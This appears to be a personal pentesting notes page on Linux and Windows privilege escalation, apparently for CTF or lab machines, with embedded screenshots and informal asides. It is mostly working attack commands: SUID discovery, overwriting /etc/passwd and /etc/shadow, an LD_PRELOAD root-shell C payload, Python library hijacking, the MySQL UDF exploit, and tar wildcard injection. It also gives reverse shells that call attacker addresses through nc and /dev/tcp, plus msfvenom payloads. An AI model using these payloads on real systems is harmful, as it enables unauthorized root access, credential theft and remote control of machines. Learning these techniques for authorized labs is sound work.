#pe 
You might want to follow this ultimate guide:
https://github.com/sujayadkesar/Linux-Privilege-Escalation


# Shell Establishing
- `python3 -c 'import pty;pty.spawn("/bin/bash")'`
- `export TERM=xterm-256color`

# Linux PrivEsc

look for executables
- `sudo -l` 
- https://gtfobins.github.io/

find executable with root privileges
- `find / -user root -perm -4000 -exec ls -ldb {} \; 2>/dev/null` 
- `find / -type f -a \( -perm -u+s -o -perm -g+s \) -exec ls -l {} \; 2> /dev/null` 

find the user flag, lol
- `find / -name user.txt 2&>/dev/null` 
- `find / -type f -name user.txt 2>/dev/null`

- Look after files that you've got version numbers for, those might have priv-esc vulnerabilities. 

# SSH

![[Pasted image 20231005160156.png]]

But in most cases, you can simply find an id_rsa file in the local directory, and simply use it to log in via ssh, using the `chmod 600 id_rsa` and `ssh -i id_rsa <ip>` commands


# NFS

- There are chances that the **NFS** is misconfigured, and the root squashing is enabled. You can check it with `cat /etc/exports`. Look after a line looks like **no_root_squash**. If you can see it, go to the attacker pc, create a directory via `mkdir /tmp/nfs` and mount it via `mount -o rw,vers=3 <target_ip>:/tmp /tmp/nfs`. Now we can generate a payload via `msfvenom -p linux/x86/exec CMD="/bin/bash -p" -f elf -o /tmp/nfs/shell.elf`. Make sure that you give full permission to it via `chmod +xs /tmp/nfs/shell.elf`. Then, you can run the file on the target machine by simply typing `/tmp/shell.elf`1

- `python -c 'import os; os.execl("/bin/sh", "sh", "-p")'` or  `python -c 'import pty;pty.spawn("/bin/bash")'

- The user might have tried log into the root account by typing its password into the terminal, in this case, `cat ~/.*history | less` can find it

- If we can find an **openvpn** file, it writes where its credentials are stored, and we might have the ability to check it.

# SUID / SGID

- FInd all executables: `find / -type f -a \( -perm -u+s -o -perm -g+s \) -exec ls -l {} \; 2> /dev/null`

lusta vagyok bazdmeg
![[Pasted image 20231005155933.png]]

- Environment Variables
![[Pasted image 20231005160009.png]]

- Abusing shell features 
![[Pasted image 20231005160052.png]]
![[Pasted image 20231005160107.png]]

# Hash

- Exploiting a writable /etc/passwd file looks like that we generate a password hash, for example:
	generate a new pass hash woth the command `openssl passwd 123`
	Then paste the hash between the first and the second **:** of the hash of the root user line
	You can now `su root` with the passwd you gave
	![[Pasted image 20231002012542.png]]

- Exploiting a readable /etc/shadow file: if we can cat out the `/etc/shadow` file, we might be able to crack it, for example with john

- Exploit writable /etc/shadow file: we can generate a password using `mkpasswd -m sha-512 <password>`. Then replace it with the root hash, and simply log into the root account with the password given.

# Sudo -l

- If the `sudo -l` writes a line looks like **env_keep+=LD_PRELOAD, env_keep+=LD_LIBRARY_PATH**, you can add a file called preload.c
	``` c
	#include <stdio.h>
	#include <sys/types.h>
	#include <stdlib.h>
	
	void _init() {
	unsetenv("LD_PRELOAD");
	setresuid(0,0,0);
	system("/bin/bash -p");
}
```
	into the /tmp folder via ``gcc -fPIC -shared -nostartfiles -o /tmp/preload.so /home/user/tools/sudo/preload.c``. Then, you can set LD_PRELOAD via `sudo LD_PRELOAD=/tmp/preload.so <a program has sudo permission (sudo -l)>`. Now a root shell should spawn. There is another way comes from this topic, via the commands: `ldd /usr/sbin/apache2`, `gcc -o /tmp/libcrypt.so.1 -shared -fPIC /home/user/tools/sudo/library_path.c` and `sudo LD_LIBRARY_PATH=/tmp apache2`. 

# Python Libraries

Let's say you have a root-executive python file. If the file is set to use a **library** to do something, you could copy that lib file inside `/tmp`, and modify it's value (to run a command, or execute a shell). 

## Here is How:

Let's say you have a file, that starts like 

```python
import hashlib
... etc bla bla bla...
```


You can simply create a file, and set your command to it:

```shell
touch /tmp/hashlib.py

echo "import os" > /tmp/hashlib.py && echo "os.system('whoami')" >> /tmp/hashlib.py

```
which then should look like this:
![[Pasted image 20250201154815.png]]

For last but not least, use the variable `PYTHONPATH`, and run the script, using the following command:

`sudo PYTHONPATH=/tmp/ /usr/bin/python3 /home/user/fileyouhaverootperm.py`


After you ran it, you should see if it's working, in a way like:
![[Pasted image 20250201155105.png]]


# MySQL

- Mysql service is running as root, and the service does not requires a password. In this case, we get out a root shell via mysql-udf. Here is the guide: `cd /home/user/tools/mysql-udf`. Then compile the raptor_udf2.c exploit with the commands `gcc -g -c raptor_udf2.c -fPIC` and `gcc -g -shared -Wl,-soname,raptor_udf2.so -o raptor_udf2.so raptor_udf2.o -lc`. then you connect to thr mysql service as root via `mysql -u root`. Then, you can create a table and drive the exploit into a root bash, with the following commands: `use mysql;
	`create table foo(line blob);`
	`insert into foo values(load_file('/home/user/tools/mysql-udf/raptor_udf2.so'));`
	`select * from foo into dumpfile '/usr/lib/mysql/plugin/raptor_udf2.so'; `
	`create function do_system returns integer soname 'raptor_udf2.so';`
	Then, you can copy your /bin/bash into a rootbash via `select do_system('cp /bin/bash /tmp/rootbash; chmod +xs /tmp/rootbash');`. Now you can quit the mysql and run `/tmp/rootbash -p`

# Crontab

- Take a look a the crontab file via the command `cat /etc/crontab` You can see that we have root permission to our home directory (/home/user), so we can simply run a chmod file, and recreate (overwrite.sh in this case) to our directory which contains the following lines:
	![[Pasted image 20231002014036.png]]
	then we make it executable via the command `chmod +x overwrite.sh`
	then, we can simply run the program with the -p flag: `/tmp/rootbash -p`

- In case you have a file, that uses **tar** with root, and uses a _*_ regexp to do that, like in the following case:
	![[Pasted image 20250118050707.png]]
	You could manipulate the process of how the tar is **getting processed**! 
	If you add these flags to the tar command, you could run another script, with the same privileges. To do that, you should first create a file that launches a shell (in whatever directory, but work from only one)
	Then manipulate the tar process, by creating the **flags of the tar command**, into your current directory. You can do that, by:
	
```shell

echo "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc<yourip> 1337 >/tmp/f" > shell.sh
touch "/dir/youhave/permissionto/--checkpoint-action=exec=sh shell.sh"
touch "/dir/youhave/permissionto/--checkpoint=1"

```
Now, you can setup your nc listener on the port you've given.
	If you execute the file from the directory, where you have the **checkpoint flags**, and the shell file, the tar will take it as it's flag, and execute the file via it, with it's permission. So if the file has root permissions, a root shell will connect back through nc B)

- If we have a special directory, for what file do we have access for, we can check for its lines. In this example, we have the tar command in our root-privilleged file. In this case, we can create a rev-shell (`msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.10.10.10 LPORT=4444 -f elf -o shell.elf`) to our home directory, and give run-permission to it (`chmod +x /home/user/shell.elf`). then run it with `sudo shell.elf` (or idk what the fuck was I thinking here)

- If you have got sudo permissions for vi, you can run `sudo vi` and type `:!sh`

- run `cat /etc/crontab` and if you got any root files, you can write a generated shell to it. for example, run `msfvenom -p cmd/unix/reverse_netcat lhost=LOCALIP lport=8888 R` and echo the output to the writable file, and start a listener with netcat. Run the file, and it should give back a terminal. Here is another example: `cat /etc/crontab` shows
- ![[Pasted image 20231002200802.png]]
if it's writable, we can modify it into a command like
``` bash
#!/bin/bash  
bash -i >& /dev/tcp/10.10.10.10/4444 0>&1`
```
  then start a netcat listener via `nc -nvlp 4444` and run the file with sudo

# Windows PrivEsc

- There is an automatized tool called PowerUp, which can lood after common windows privilege escalation misconfigurations. here is the script: https://github.com/PowerShellMafia/PowerSploit/blob/master/Privesc/PowerUp.ps1. We upload it to its home directory, and execute `load powershell` and `poqershell_shell`.To start a scan , we need to run the command `.\PowerUp.ps1`  in our home directory, then type `Invoke_AllChecks`. 


Another script for it: 
- https://lolbas-project.github.io/ 